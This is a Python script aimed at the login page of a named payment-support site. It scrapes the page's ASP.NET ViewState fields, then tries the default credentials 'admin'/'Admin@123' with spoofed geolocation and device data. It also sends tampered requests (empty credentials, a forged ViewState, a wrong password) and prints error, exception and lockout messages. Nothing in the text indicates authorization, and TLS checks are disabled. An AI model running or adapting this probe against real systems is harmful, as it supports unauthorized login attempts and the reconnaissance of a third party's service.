import requests,re,sys,json
requests.packages.urllib3.disable_warnings()
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
SUP="https://support.setupay.co.in/"

def fld(h,n):
    m=re.search("name=\""+re.escape(n)+"\"[^>]*?value=\"([^\"]*)\"",h)
    return m.group(1) if m else ""

def run(tag,mut):
    s=requests.Session(); s.headers.update({"User-Agent":UA,"Accept":"text/html,*/*"})
    h=s.get(SUP,verify=False,timeout=25).text
    base={"__EVENTTARGET":"btnLogin","__EVENTARGUMENT":"","__VIEWSTATE":fld(h,"__VIEWSTATE"),"__VIEWSTATEGENERATOR":fld(h,"__VIEWSTATEGENERATOR"),"__EVENTVALIDATION":fld(h,"__EVENTVALIDATION"),"txtloginid":"admin","txtpassword":"Admin@123","spRemember":"on","btnLogin":"Sign In","hdnLatitude":"28.6139","hdnLongitude":"77.2090","hdnAccuracy":"10","hdnGeoStatus":"granted","hdnDeviceInfo":UA,"hdnTimeZone":"Asia/Kolkata","hdnScreen":"1920x1080"}
    base.update(mut)
    r=s.post(SUP,data=base,verify=False,timeout=25)
    t=r.text; low=t.lower()
    marks=[k for k in ["viewstate","mac","error","exception","invalid","required","locked","granted","location"] if k in low]
    print("RUN "+tag+" st="+str(r.status_code)+" url="+r.url+" len="+str(len(t))+" marks="+json.dumps(marks))
    for k in ["Validation of viewstate","Exception","ViewState"]:
        i=low.find(k.lower())
        if i>=0: print("  SNIP="+re.sub(r"\s+"," ",t[max(0,i-100):i+250]))

if __name__=="__main__":
    print("GETBASE")
    s=requests.Session(); s.headers.update({"User-Agent":UA})
    r=s.get(SUP,verify=False,timeout=25); print("GET len="+str(len(r.text)))
    run("emptycreds",{"txtloginid":"","txtpassword":""})
    run("noeventtarget",{"__EVENTTARGET":""})
    run("badviewstate",{"__VIEWSTATE":"AAAA"})
    run("badpass",{"txtpassword":"zzzzzzzz"})
